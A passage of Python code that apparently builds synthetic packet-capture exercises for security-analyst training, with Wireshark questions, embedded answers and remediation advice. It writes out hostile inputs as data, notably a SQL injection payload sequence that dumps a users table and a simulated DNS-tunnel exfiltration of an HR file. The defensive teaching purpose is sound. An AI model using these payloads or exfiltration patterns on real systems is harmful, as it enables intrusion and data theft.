

def sc_http_login(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 120, hosts=4)
    victim = users[0]
    srv = W.SERVERS["APP01"]["ip"]
    host = "dispatch.kestrel.local"
    uname = W.WORKSTATIONS[host_of(victim)]["user"] if host_of(victim) in W.WORKSTATIONS else "ipatel"
    pw = rng.choice(["Dispatch!2026", "Pelican#77", "Gulf-Coast-9"])
    t = c.t0 + 40
    login_page = b"<html><form method='post' action='/login'><input name='username'><input name='password' type='password'></form></html>"
    f = c.http(t, victim, host, srv, "GET", "/login", 200, resp_body=login_page, server="Microsoft-IIS/10.0", close=False)
    bad_pw = pw.lower()
    body = f"username={uname}&password={bad_pw.replace('!', '%21').replace('#', '%23')}".encode()
    c.http(f.t + 4, victim, host, srv, "POST", "/login", 200, body=body, resp_body=b"<html>Invalid username or password</html>",
           server="Microsoft-IIS/10.0", resolve=False, close=False, flow=f)
    body = f"username={uname}&password={pw.replace('!', '%21').replace('#', '%23')}".encode()
    c.http(f.t + 6, victim, host, srv, "POST", "/login", 302, body=body, resp_body=b"", server="Microsoft-IIS/10.0",
           resp_extra={"Location": "/dashboard", "Set-Cookie": "SESSIONID=" + hashlib.md5(str(seed).encode()).hexdigest() + "; HttpOnly"},
           resolve=False, close=True, flow=f)
    qs = [
        Q("user", "The dispatch app login page is plain HTTP. Which username was typed?", "text", uname,
          ["Filter: http.request.method == \"POST\"", "Expand HTML Form URL Encoded in the details pane."],
          flt='http.request.method == "POST"', field="urlencoded-form.value"),
        Q("first", "The first attempt failed. How can you tell from the server's answer?", "choice", "It returned 200 with 'Invalid username or password'",
          choices=["It returned 200 with 'Invalid username or password'", "It returned 302 to /dashboard", "It returned 404", "The connection was reset"]),
        Q("pw", "What is the CORRECT password? (as typed, decoded from the form)", "text", pw,
          ["The successful POST is answered with 302 Found → /dashboard.", "Form values are URL-encoded: %21 = !, %23 = #."],
          "Login forms over plain HTTP expose credentials to anyone who can capture the traffic - this is why HTTPS everywhere matters."),
        Q("cookie", "After a good login the server hands out a session cookie. Which header carries it?", "choice", "Set-Cookie",
          choices=["Set-Cookie", "Cookie", "Authorization", "Location"], flt="http.set_cookie", field="http.set_cookie", verify=None),
        Q("fix", "What is the right fix for this finding?", "choice", "Serve the app over HTTPS (TLS) and redirect HTTP to HTTPS",
          choices=["Serve the app over HTTPS (TLS) and redirect HTTP to HTTPS", "Make passwords longer", "Block port 443", "Turn off cookies"]),
    ]
    return finish(c, "http_login", "Passwords in the clear", "A pentest finding says the dispatch app 'sends credentials in clear text'. Prove it with a capture.",
                  qs, ["http", "creds"], "Credential attacks", level, {"user": uname, "password": pw})


def sc_basic_auth(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 90, hosts=3)
    u = users[0]
    srv = W.SERVERS["BKP01"]["ip"]
    cred = f"{rng.choice(['backupadmin', 'svc_backup', 'rcole'])}:{rng.choice(['Tape$2026', 'Vault-889', 'Offsite!Go'])}"
    b64 = base64.b64encode(cred.encode()).decode()
    t = c.t0 + 30
    f = c.http(t, u, "bkp01.kestrel.local", srv, "GET", "/console/", 401, resp_body=b"<h1>401 Unauthorized</h1>", server="lighttpd/1.4.69",
               resp_extra={"WWW-Authenticate": 'Basic realm="Backup Console"'}, close=False)
    c.http(f.t + 3, u, "bkp01.kestrel.local", srv, "GET", "/console/", 200, resp_body=b"<html><h1>Backup jobs</h1></html>", server="lighttpd/1.4.69",
           extra={"Authorization": "Basic " + b64}, resolve=False, flow=f)
    qs = [
        Q("hdr", "Which HTTP header carries the login?", "choice", "Authorization", choices=["Authorization", "Cookie", "WWW-Authenticate", "Set-Cookie"],
          flt="http.authorization", field="http.authorization", verify=None),
        Q("b64", "What is the Base64 text after 'Basic'?", "text", b64, ["Filter: http.authorization"], flt="http.authorization", field="http.authorization", verify=None),
        Q("cred", "Decode it. What are the username and password? (user:password)", "text", cred,
          ["Wireshark decodes it for you: expand the Authorization line → Credentials.", "Or use the SOC Decoder / CyberChef 'From Base64'."],
          "Basic auth is only Base64 - an ENCODING, not encryption. Anyone can reverse it.", flt="http.authbasic", field="http.authbasic"),
        Q("encoding", "Base64 is…", "choice", "An encoding - anyone can reverse it", choices=["An encoding - anyone can reverse it", "Strong encryption", "A one-way hash"]),
    ]
    return finish(c, "basic_auth", "Base64 is not encryption", "The backup console uses HTTP Basic authentication. Show the team why that's a problem.",
                  qs, ["http", "creds"], "Credential attacks", level, {"cred": cred})


def sc_telnet(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 90, hosts=3)
    admin = W.WORKSTATIONS["WS17"]["ip"]
    dev = "10.0.0.2"
    user = "netadmin"
    pw = rng.choice(["Cisco#Core1", "Sw1tch-Pass", "Core!Rtr26"])
    cmd = rng.choice(["show running-config", "show ip interface brief", "show vlan brief"])
    t = c.t0 + 30
    f = c.cap.tcp(admin, c.eport(admin), dev, 23, t)
    f.handshake()
    f.send(b"\r\nUser Access Verification\r\n\r\nUsername: ", False)
    for ch in user.encode() + b"\r":
        f.send(bytes([ch]), gap=rng.uniform(0.08, 0.25))
        f.send(bytes([ch]) if ch != 13 else b"\r\n", False, gap=0.001)
    f.send(b"Password: ", False)
    for ch in pw.encode() + b"\r":
        f.send(bytes([ch]), gap=rng.uniform(0.08, 0.25))
    f.send(b"\r\nCORE-SW1>", False)
    for ch in b"enable\r":
        f.send(bytes([ch]), gap=0.1)
        f.send(bytes([ch]) if ch != 13 else b"\r\n", False, gap=0.001)
    f.send(b"Password: ", False)
    for ch in pw.encode() + b"\r":
        f.send(bytes([ch]), gap=0.12)
    f.send(b"\r\nCORE-SW1#", False)
    for ch in cmd.encode() + b"\r":
        f.send(bytes([ch]), gap=0.09)
        f.send(bytes([ch]) if ch != 13 else b"\r\n", False, gap=0.001)
    f.send(b"Building configuration...\r\n\r\nCurrent configuration : 4210 bytes\r\n!\r\nhostname CORE-SW1\r\n!\r\nend\r\n\r\nCORE-SW1#", False)
    f.close()
    qs = [
        Q("dev", "Which device was managed over Telnet?", "ip", dev, ["Filter: telnet"], flt="telnet", field="ip.dst", verify=None),
        Q("user", "Which username was used?", "text", user, ["Right-click a Telnet packet → Follow → TCP Stream.",
                                                           "The server echoes each typed letter back, so the username appears in the server's (blue) text."]),
        Q("pw", "Which password was used?", "text", pw, ["Passwords are NOT echoed - look at what the CLIENT (red) sent after 'Password:'."],
          "Telnet sends every keystroke in clear text. Switch management must use SSH."),
        Q("cmd", "Which command did the admin run after enable?", "text", cmd),
        Q("fix", "What should replace Telnet for managing network devices?", "choice", "SSH", choices=["SSH", "FTP", "HTTP", "SNMPv1"]),
    ]
    return finish(c, "telnet", "Telnet still lives", "An audit found Telnet enabled on the core switch. Show exactly what an eavesdropper would see.",
                  qs, ["telnet", "creds"], "Credential attacks", level, {"pw": pw})


def _stub_file(name, size_hint, rng):
    head = b"MZ" + bytes(58) + b"\x80\x00\x00\x00"
    body = (f"\n{TRAINING_MARK}\nFile name in the scenario: {name}\n").encode()
    filler = ("TRAINING-" * ((size_hint // 9) + 1)).encode()[:max(0, size_hint - len(head) - len(body))]
    return head + body + filler


def sc_malware_download(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 150, hosts=3 + level)
    victim = users[0]
    dom = "files-" + rand_label(rng, 5) + ".top"
    ip = ext_ip(rng)
    fname = rng.choice(["Invoice_8821.exe", "Shipping_Label_Update.exe", "Payment_Remittance.scr", "Scan_0045.exe"])
    data = _stub_file(fname, rng.randint(18000, 42000), rng)
    sha = hashlib.sha256(data).hexdigest()
    t = c.t0 + 60
    lure = "share-" + rand_label(rng, 4) + ".click"
    lure_ip = ext_ip(rng)
    page = f"<html><body>Your document is ready... <script>location='http://{dom}/dl/{fname}'</script></body></html>".encode()
    f = c.http(t, victim, lure, lure_ip, "GET", "/doc/view?id=" + str(rng.randint(10000, 99999)), 200, resp_body=page,
               ua=W.UA_NORMAL[0], server="nginx/1.18.0")
    g = c.http(f.t + 1.2, victim, dom, ip, "GET", f"/dl/{fname}", 200, resp_body=data, ctype="application/octet-stream", ua=W.UA_NORMAL[0],
               server="Apache", extra={"Referer": f"http://{lure}/"}, resp_extra={"Content-Disposition": f'attachment; filename="{fname}"'})
    qs = [
        Q("victim", "Which internal host downloaded a program?", "ip", victim, ["Filter: http.request", "Look for a GET of an .exe / .scr file."],
          flt='http.request.uri contains ".exe" || http.request.uri contains ".scr"', field="ip.src"),
        Q("file", "What is the file name?", "text", fname, ["File → Export Objects → HTTP lists every file carried over HTTP."],
          flt=f'http.request.uri contains "{fname}"', field="http.request.uri", verify=None),
        Q("dom", "From which domain?", "text", dom, flt=f'http.request.uri contains "{fname}"', field="http.host"),
        Q("ip", "Which server IP sent it?", "ip", ip, flt=f'http.response && ip.src == {ip}', field="ip.src", verify=None),
        Q("lure", "How did the browser get there? Which site sent it to the download (the Referer)?", "text", [lure, f"http://{lure}/", f"http://{lure}"],
          ["Open the GET for the file and read the Referer header."], flt=f'http.referer', field="http.host", verify=None),
        Q("size", "How many bytes is the file? (Export Objects shows the size)", "int", len(data), ["The Content-Length header of the response has it too."],
          flt=f'http.response && ip.src == {ip}', field="http.content_length"),
        Q("magic", "The file starts with the two bytes 4D 5A. What does that 'magic number' tell you?", "choice", "It is a Windows executable (MZ / PE)",
          choices=["It is a Windows executable (MZ / PE)", "It is a ZIP archive", "It is a PDF", "It is a JPEG picture"],
          explain="'MZ' = Windows executable. ZIP/Office = 50 4B ('PK'), PDF = 25 50 44 46 ('%PDF'), ELF (Linux) = 7F 45 4C 46."),
        Q("sha", "Export the object and hash it (Get-FileHash in PowerShell, or the hash button here). What is the SHA-256? (first 12 characters are enough)", "prefix",
          sha, ["In real Wireshark: File → Export Objects → HTTP → Save, then PowerShell: Get-FileHash .\\file -Algorithm SHA256"],
          "You'd search this hash in threat intel (VirusTotal etc.) and in your EDR to find other infected machines.", pts=15),
        VERDICT("Malware download"),
    ]
    return finish(c, "malware_download", "Your document is ready", f"EDR on {host_of(victim)} flagged a new unsigned program in Downloads. "
                  "Find where it came from in the packet capture.", qs, ["http", "malware", "objects"], "Malware", level,
                  {"victim": victim, "file": fname, "sha256": sha})


def sc_beacon(seed, level=1, tls=None):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 600, hosts=3 + level, rate=0.5)
    victim = users[-1]
    tls = (level >= 3 and rng.random() < 0.6) if tls is None else tls
    dom = evil_domain(rng)
    ip = ext_ip(rng)
    interval = rng.choice([30, 45, 60, 90])
    jitter = 0 if level == 1 else (2 if level == 2 else 5)
    bot_id = "".join(rng.choice("0123456789abcdef") for _ in range(16))
    ua = rng.choice(["Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)", "Microsoft-CryptoAPI/10.0", "WinHTTP Example/1.0"])
    t = c.t0 + rng.uniform(5, 20)
    c.resolve(t, victim, dom, ip, ttl=60)
    n = 0
    while t < c.t0 + 590:
        if tls:
            c.tls_visit(t, victim, dom, ip=ip, kb_down=1, resolve=False)
        else:
            c.http(t, victim, dom, ip, "GET", f"/api/v2/check?id={bot_id}", 200, resp_body=b'{"cmd":"sleep"}', ctype="application/json",
                   ua=ua, server="nginx", resolve=False)
        n += 1
        t += interval + rng.uniform(-jitter, jitter)
    if tls:
        qs = [Q("dom", "This host connects to the same rare site over and over. Which name (SNI)?", "text", dom,
                ["Statistics → Conversations → IPv4 — one external IP with many short conversations.", "Then filter tls.handshake.type == 1 to read the SNI."],
                flt="tls.handshake.type == 1", field="tls.handshake.extensions_server_name", verify=None)]
    else:
        qs = [Q("dom", "This host polls one site over and over. Which domain?", "text", dom, ["Filter: http.request and look at the Host column / http.host."],
                flt=f'http.host == "{dom}"', field="http.host")]
    qs += [
        Q("victim", "Which internal host is beaconing?", "ip", victim, flt=f"ip.dst == {ip}", field="ip.src"),
        Q("ip", "What is the C2 server's IP?", "ip", ip, flt=f'dns.qry.name == "{dom}" && dns.flags.response == 1', field="dns.a"),
        Q("interval", "Roughly how many seconds between check-ins?", "int", interval, ["Filter the beacon's SYN packets and look at the Time column.",
                                                                                     "View → Time Display Format → Seconds Since Previous Displayed Packet makes it easy."],
          "Machines check in on a timer; people don't. Regular intervals (even with a little random 'jitter') are the classic C2 signal.", tol=max(3, jitter + 2)),
        Q("count", "How many times did it check in during this capture?", "int", n,
          [f"Filter: ip.dst == {ip} && tcp.flags == 0x002 and read Displayed."], flt=f"ip.src == {victim} && ip.dst == {ip} && tcp.flags == 0x002", verify="count"),
    ]
    if not tls:
        qs.append(Q("ua", "Which User-Agent does the implant use?", "text", ua, ["It's in every beacon request."], flt=f'http.host == "{dom}"', field="http.user_agent"))
        qs.append(Q("botid", "Each beacon carries an ID for the infected machine. What is it?", "text", bot_id, ["Look at the request URI."],
                    flt=f'http.host == "{dom}"', field="http.request.uri.query.parameter", verify=None))
    qs.append(VERDICT("Command-and-control beaconing"))
    return finish(c, "beacon", "Like clockwork" + (" (encrypted)" if tls else ""),
                  "Threat intel says a new loader is phoning home 'every minute or so'. Ten minutes of traffic from the office - find the implant.",
                  qs, ["http" if not tls else "tls", "c2"], "Malware", level, {"victim": victim, "domain": dom, "ip": ip, "interval": interval})


def _b32(data):
    return base64.b32encode(data).decode().rstrip("=").lower()


def sc_dns_tunnel(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 180, hosts=3 + level)
    victim = users[0]
    base = rand_label(rng, 7) + rng.choice([".top", ".xyz", ".info"])
    secret = (f"FILE:hr_salaries_2026.xlsx|{TRAINING_MARK}|" + "x" * 300).encode()
    chunks = [secret[i:i + 30] for i in range(0, len(secret), 30)]
    t = c.t0 + 30
    for i, ch in enumerate(chunks):
        name = f"{_b32(ch)}.{i}.{base}"
        q = c.qid()
        sp = c.eport(victim)
        c.cap.udp(t, victim, sp, DNS_SRV, 53, N.dns_query(q, name, "TXT"))
        c.cap.udp(t + rng.uniform(0.05, 0.15), DNS_SRV, 53, victim, sp, N.dns_response(q, name, "TXT", [("TXT", "ack" + str(i), 0)]))
        t += rng.uniform(0.4, 1.5)
    first = _b32(chunks[0])
    qs = [
        Q("victim", "Which host is sending unusually long DNS queries?", "ip", victim,
          ["Filter: len(dns.qry.name) > 50", "Normal names are short; tunnels pack data into the name."], flt="len(dns.qry.name) > 50 && dns.flags.response == 0", field="ip.src"),
        Q("dom", "Which domain do all the long queries end in?", "text", base, flt="len(dns.qry.name) > 50", field="dns.qry.name", verify=None),
        Q("type", "Which DNS record type do they ask for?", "choice", "TXT", choices=["A", "AAAA", "TXT", "MX"], flt="len(dns.qry.name) > 50", field="dns.qry.type", verify=None),
        Q("count", "How many tunnel queries are there?", "int", len(chunks), flt=f'dns.qry.name contains "{base}" && dns.flags.response == 0', verify="count"),
        Q("decode", "The first label of the first query is Base32 text. Decode it (SOC Decoder or CyberChef 'From Base32'). Which file name does it mention?",
          "text", "hr_salaries_2026.xlsx", [f"First label: {first[:20]}… (add '=' padding if your decoder needs it)."],
          "DNS tunnelling hides data in queries to a domain the attacker controls - the company's own DNS server forwards it out for them.", pts=15),
        VERDICT("Data exfiltration"),
    ]
    return finish(c, "dns_tunnel", "Data through the DNS pipe", "The DNS server's query rate for one workstation jumped 40x. Normal browsing, or something else?",
                  qs, ["dns", "exfil"], "Exfiltration", level, {"victim": victim, "domain": base})


def sc_arp_spoof(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 120, hosts=4)
    attacker = rng.choice([ip for ip in ws_ips() if ip not in users])
    amac = N.mac_for(attacker)
    victim = users[0]
    t = c.t0 + 30
    n = 0
    while t < c.t0 + 110:
        c.cap.arp(t, 2, amac, GW, N.mac_for(victim), victim)
        c.cap.arp(t + 0.001, 2, amac, victim, GW_MAC, GW)
        n += 2
        t += rng.uniform(1.8, 2.2)
    qs = [
        Q("ip", "Which IP address is being claimed by two different MAC addresses?", "ip", GW,
          ["Filter: arp.opcode == 2 (replies)", "Wireshark's real version also flags 'duplicate use of IP detected'."], flt=f"arp.opcode == 2 && eth.src == {amac}", field="arp.src.proto_ipv4", verify=None),
        Q("real", "What is the REAL MAC address of the gateway (10.20.0.1)?", "mac", GW_MAC, ["Look at earlier ARP replies from the gateway that weren't asked by the attacker."],
          flt=f"arp.opcode == 2 && arp.src.proto_ipv4 == {GW} && eth.src != {amac}", field="arp.src.hw_mac"),
        Q("amac", "What MAC address is the attacker using?", "mac", amac, flt=f"arp.opcode == 2 && eth.src == {amac}", field="eth.src"),
        Q("aip", "Which workstation IP owns that MAC normally (it also uses it for its own traffic)?", "ip", attacker, ["Look for the MAC in non-ARP packets: eth.src == <mac> && ip"]),
        Q("victim", "Which host is being poisoned (told that the gateway is at the attacker's MAC)?", "ip", victim,
          flt=f"arp.opcode == 2 && eth.src == {amac} && arp.src.proto_ipv4 == {GW}", field="arp.dst.proto_ipv4"),
        Q("why", "Why send unrequested ARP replies every 2 seconds?", "choice", "To keep the victim's ARP cache poisoned so its traffic goes through the attacker",
          choices=["To keep the victim's ARP cache poisoned so its traffic goes through the attacker", "To speed up the network", "To renew a DHCP lease"]),
        VERDICT("Man-in-the-middle (ARP spoofing)"),
    ]
    # the attacker workstation also does normal stuff so its MAC/IP pair is discoverable
    c.tls_visit(c.t0 + 12, attacker, "www.google.com")
    return finish(c, "arp_spoof", "Who is the gateway, really?", "Users on the 10.20 VLAN report 'slow internet' and certificate warnings. Check layer 2.",
                  qs, ["arp", "mitm"], "Network attacks", level, {"attacker": attacker, "victim": victim})


def sc_rogue_dhcp(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    noise(c, c.t0, 90, hosts=3)
    rogue = rng.choice([ip for ip in ws_ips()])
    client_mac = N.mac_for("10.20.9.77")
    xid = rng.randint(1, 2 ** 32 - 1)
    t = c.t0 + 30
    c.cap.udp(t, "0.0.0.0", 68, "255.255.255.255", 67, N.dhcp_msg(1, xid, client_mac, 1, opts=[(12, b"LAPTOP-NEW22"), (55, b"\x01\x03\x06\x0f")]),
              smac=client_mac, dmac=N.BROADCAST)
    evil_gw = rogue
    offered_bad = "10.20.9.150"
    c.cap.udp(t + 0.002, rogue, 67, offered_bad, 68, N.dhcp_msg(2, xid, client_mac, 2, yiaddr=offered_bad, opts=[
        (54, N.ip_b(rogue)), (51, (3600).to_bytes(4, "big")), (1, N.ip_b("255.255.0.0")), (3, N.ip_b(evil_gw)), (6, N.ip_b(rogue))]), dmac=client_mac)
    c.cap.udp(t + 0.004, GW, 67, "10.20.9.77", 68, N.dhcp_msg(2, xid, client_mac, 2, yiaddr="10.20.9.77", opts=[
        (54, N.ip_b(GW)), (51, (86400).to_bytes(4, "big")), (1, N.ip_b("255.255.0.0")), (3, N.ip_b(GW)), (6, N.ip_b(DNS_SRV))]), dmac=client_mac)
    c.cap.udp(t + 0.01, "0.0.0.0", 68, "255.255.255.255", 67, N.dhcp_msg(1, xid, client_mac, 3, opts=[
        (50, N.ip_b(offered_bad)), (54, N.ip_b(rogue)), (12, b"LAPTOP-NEW22")]), smac=client_mac, dmac=N.BROADCAST)
    c.cap.udp(t + 0.012, rogue, 67, offered_bad, 68, N.dhcp_msg(2, xid, client_mac, 5, yiaddr=offered_bad, opts=[
        (54, N.ip_b(rogue)), (51, (3600).to_bytes(4, "big")), (1, N.ip_b("255.255.0.0")), (3, N.ip_b(evil_gw)), (6, N.ip_b(rogue))]), dmac=client_mac)
    qs = [
        Q("offers", "How many DHCP Offers answered the laptop's Discover?", "int", 2, ["Filter: dhcp.option.dhcp == 2"], flt="dhcp.option.dhcp == 2", verify="count"),
        Q("rogue", "The real DHCP service is on the gateway (10.20.0.1). Which IP is the ROGUE DHCP server?", "ip", rogue,
          flt=f"dhcp.option.dhcp == 2 && !(ip.src == {GW})", field="dhcp.option.dhcp_server_id"),
        Q("chosen", "Which server's offer did the laptop accept? (DHCP Request → Server Identifier)", "ip", rogue, flt="dhcp.option.dhcp == 3", field="dhcp.option.dhcp_server_id"),
        Q("dns", "Which DNS server does the rogue hand out?", "ip", rogue, flt=f"dhcp.option.dhcp == 5", field="dhcp.option.domain_name_server"),
        Q("impact", "Why is that dangerous?", "choice", "The attacker controls the laptop's gateway and DNS - it can redirect or watch its traffic",
          choices=["The attacker controls the laptop's gateway and DNS - it can redirect or watch its traffic", "The laptop gets a shorter lease", "It uses more bandwidth"]),
        Q("control", "Which switch feature blocks rogue DHCP servers?", "choice", "DHCP snooping", choices=["DHCP snooping", "Port mirroring", "Spanning tree", "Jumbo frames"]),
    ]
    return finish(c, "rogue_dhcp", "Two answers to one question", "A new laptop got an odd IP address and can't reach the intranet. Look at its DHCP conversation.",
                  qs, ["dhcp", "mitm"], "Network attacks", level, {"rogue": rogue})


def sc_llmnr(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    users = noise(c, c.t0, 90, hosts=4)
    victim = users[0]
    attacker = rng.choice([ip for ip in ws_ips() if ip not in users])
    typo = rng.choice(["fileshrae", "fs0l", "printserv", "sharepoitn"])
    t = c.t0 + 30
    q = c.qid()
    sp = c.eport(victim)
    c.cap.udp(t, victim, sp, "224.0.0.252", 5355, N.dns_query(q, typo, rd=False), ttl=1)
    c.cap.udp(t + 0.0007, attacker, 5355, victim, sp, N.dns_response(q, typo, "A", [("A", attacker, 30)]))
    f = c.cap.tcp(victim, c.eport(victim), attacker, 445, t + 0.002)
    f.handshake()
    f.close()
    c.tls_visit(c.t0 + 5, attacker, "www.google.com")
    qs = [
        Q("name", "The user mistyped a share name; DNS didn't know it, so Windows asked the whole subnet with LLMNR. Which name?", "text", typo,
          ["Filter: llmnr"], flt="llmnr && dns.flags.response == 0", field="dns.qry.name"),
        Q("responder", "Who answered the broadcast question?", "ip", attacker, flt="llmnr && dns.flags.response == 1", field="ip.src"),
        Q("port", "Right after the answer, the victim connected to that host. On which TCP port?", "int", 445, flt=f"ip.dst == {attacker} && tcp.flags == 0x002", field="tcp.dstport", verify=None),
        Q("why", "Why is port 445 bad news here?", "choice", "SMB will try to log in with the user's Windows (NTLM) credentials - the attacker can capture the hash",
          choices=["SMB will try to log in with the user's Windows (NTLM) credentials - the attacker can capture the hash", "It's the web port", "It's always blocked"]),
        Q("fix", "Which hardening stops this attack class?", "choice", "Disable LLMNR and NBT-NS via Group Policy",
          choices=["Disable LLMNR and NBT-NS via Group Policy", "Open port 5355 on the firewall", "Use longer share names"]),
    ]
    return finish(c, "llmnr", "Anybody know 'fileshrae'?", "A host started sending SMB to a workstation instead of the file server. Something answered a question it shouldn't have.",
                  qs, ["llmnr", "creds"], "Network attacks", level, {"attacker": attacker})


def sc_syn_flood(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    noise(c, c.t0, 60, hosts=3)
    target = W.SERVERS["WEB01"]["ip"]
    port = rng.choice([443, 80])
    n = 400 + 150 * level
    t = c.t0 + 20
    srcs = set()
    for i in range(n):
        s = f"{rng.choice(['203.0.113', '198.51.100', '192.0.2'])}.{rng.randint(1, 254)}"
        srcs.add(s)
        sp = rng.randint(1024, 65535)
        seq0 = rng.randint(1, 2 ** 31)
        c.cap.raw_tcp(t, s, sp, target, port, seq0, 0, N.F_SYN, win=rng.choice([512, 1024, 2048, 64240]), ttl=rng.randint(40, 250))
        if i % 5 == 0:
            c.cap.raw_tcp(t + 0.0003, target, port, s, sp, rng.randint(1, 2 ** 31), seq0 + 1, N.F_SYN | N.F_ACK, win=64240)
        t += rng.uniform(0.0005, 0.004)
    qs = [
        Q("target", "Which server is being hit?", "ip", target, flt="tcp.flags == 0x002", field="ip.dst", verify=None),
        Q("port", "On which port?", "int", port, flt=f"ip.dst == {target} && tcp.flags == 0x002", field="tcp.dstport", verify=None),
        Q("syns", "How many SYN packets (no ACK) went to the server?", "int", n, ["Filter: tcp.flags == 0x002 && ip.dst == <server>"],
          flt=f"tcp.flags == 0x002 && ip.dst == {target}", verify="count"),
        Q("acks", "How many of those connections did the client ever finish with an ACK?", "int", 0, ["SYN floods never complete the handshake."]),
        Q("spoof", "The SYNs come from hundreds of addresses with random TTLs. What does that suggest?", "choice", "The source addresses are spoofed",
          choices=["The source addresses are spoofed", "Hundreds of real customers", "A normal load test"]),
        VERDICT("Denial of service (SYN flood)", ["Port scan", "Brute-force login", "Denial of service (SYN flood)", "Normal traffic - nothing malicious"]),
    ]
    return finish(c, "syn_flood", "Half-open everything", "The customer tracking portal stopped answering. The load balancer shows thousands of half-open connections.",
                  qs, ["tcp", "dos"], "Network attacks", level, {"target": target})


def sc_sqli(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    noise(c, c.t0, 120, hosts=3)
    attacker = ext_ip(rng)
    srv = W.SERVERS["WEB01"]["ip"]
    host = "track.kestrellogistics.example"
    param = rng.choice(["id", "shipment", "ref"])
    ua = TOOL_UA["sqlmap"]
    t = c.t0 + 20
    payloads = [f"KL1001", "KL1001'", "KL1001' AND 1=1-- -", "KL1001' AND 1=2-- -", "KL1001' ORDER BY 5-- -", "KL1001' ORDER BY 3-- -",
                "KL1001' UNION ALL SELECT NULL,NULL,NULL-- -", "KL1001' UNION ALL SELECT username,password_hash,email FROM users-- -"]
    f = c.cap.tcp(attacker, c.eport(attacker), srv, 80, t)
    f.handshake()
    data_req = None
    for i, pl in enumerate(payloads):
        uri = f"/track.php?{param}=" + pl.replace(" ", "%20").replace("'", "%27").replace("=", "%3D").replace(",", "%2C")
        if pl.endswith("'"):
            resp, code = b"<b>Warning</b>: mysqli_fetch_assoc(): You have an error in your SQL syntax near ''KL1001''", 500
        elif "1=2" in pl or "ORDER BY 5" in pl:
            resp, code = b"<html>No shipment found</html>", 200
        elif "FROM users" in pl:
            rows = "".join(f"<tr><td>{u}</td><td>$2y$10${rand_label(rng, 22)}</td><td>{u}@kestrellogistics.example</td></tr>" for u in
                           ["admin", "ipatel", "dpowell", "jromero", "pchen"])
            resp, code = f"<html><table>{rows}</table></html>".encode(), 200
            data_req = uri
        else:
            resp, code = b"<html>Shipment KL1001: Out for delivery</html>", 200
        f.exchange(N.http_request("GET", host, uri, ua), N.http_response(code, resp, server="Apache/2.4.58 (Ubuntu)"), think=0.05)
        f.step(rng.uniform(0.2, 0.6))
    f.close()
    qs = [
        Q("attacker", "Which IP is attacking the web app?", "ip", attacker, ["Filter: http.request.uri contains \"UNION\""], flt='http.request.uri contains "UNION"', field="ip.src"),
        Q("tool", "Which tool are they using (User-Agent)?", "text", ["sqlmap", ua], flt=f"ip.src == {attacker} && http.request", field="http.user_agent", verify=None),
        Q("param", "Which URL parameter is being injected?", "text", param, flt=f'http.request.uri contains "%27"', field="http.request.uri.query", verify=None),
        Q("err", "Which response proved the parameter is injectable (a database error)? Give its HTTP status code.", "int", 500,
          ["Filter: http.response.code >= 500"], flt="http.response.code == 500", field="http.response.code"),
        Q("table", "The last request dumped data. Which database table did it read?", "text", "users",
          ["Look at the UNION SELECT ... FROM <table> in the last request."], flt='http.request.uri contains "FROM"', field="http.request.uri", verify=None),
        Q("success", "Did the attacker get data back?", "choice", "Yes - the last response contains usernames and password hashes",
          choices=["Yes - the last response contains usernames and password hashes", "No - every request failed", "We can't know from packets"]),
        Q("filter", "Which filter finds requests containing a single quote (encoded as %27)?", "choice", 'http.request.uri contains "%27"',
          choices=['http.request.uri contains "%27"', "http.request.uri == '", "http.quote", 'http contains quote']),
    ]
    return finish(c, "sqli", "' OR the shipment", "The WAF was in monitor mode. Someone hammered track.php last night - did they get in?",
                  qs, ["http", "web"], "Web attacks", level, {"attacker": attacker})


def sc_phish_smtp(seed, level=1):
    c = Ctx(seed, level)
    rng = c.rng
    noise(c, c.t0, 90, hosts=3)
    relay = ext_ip(rng)
    mx = W.SERVERS["MAIL01"]["ip"]
    sender_dom = rng.choice(["kestre1logistics.example", "kestrel-logistics-pay.example", "fedex-deliveries.example"])
    sender = f"accounts@{sender_dom}"
    rcpt = rng.choice(["dpowell", "jromero", "gkim"]) + "@kestrellogistics.example"
    subj = rng.choice(["Overdue invoice - final notice", "Updated remittance details", "Shipment on hold - action required"])
    att = rng.choice(["Invoice_77812.docm", "Remittance_Update.xlsm", "Shipment_Hold.zip"])
    payload = (TRAINING_MARK + "\n").encode() * 40
    b64 = base64.encodebytes(payload).replace(b"\n", b"\r\n")
    msg = (f"From: \"Accounts Receivable\" <{sender}>\r\nTo: <{rcpt}>\r\nSubject: {subj}\r\nDate: Tue, 18 Nov 2026 14:12:09 +0000\r\n"
           f"Message-ID: <{rand_label(rng, 12)}@{sender_dom}>\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"b1_{rand_label(rng, 8)}\"\r\n\r\n").encode()
    bnd = msg.split(b'boundary="')[1].split(b'"')[0]
    msg += b"--" + bnd + b"\r\nContent-Type: text/plain\r\n\r\nPlease see the attached document and process today.\r\n"
    msg += b"--" + bnd + f"\r\nContent-Type: application/octet-stream; name=\"{att}\"\r\nContent-Transfer-Encoding: base64\r\nContent-Disposition: attachment; filename=\"{att}\"\r\n\r\n".encode()
    msg += b64 + b"--" + bnd + b"--\r\n.\r\n"
    t = c.t0 + 20
    f = c.cap.tcp(relay, c.eport(relay), mx, 25, t)
    f.handshake()
    for cl, sv in ((None, b"220 mail.kestrellogistics.example ESMTP\r\n"), (f"EHLO {sender_dom}\r\n".encode(), b"250-mail.kestrellogistics.example\r\n250 SIZE 52428800\r\n"),
                   (f"MAIL FROM:<{sender}>\r\n".encode(), b"250 2.1.0 Ok\r\n"), (f"RCPT TO:<{rcpt}>\r\n".encode(), b"250 2.1.5 Ok\r\n"),
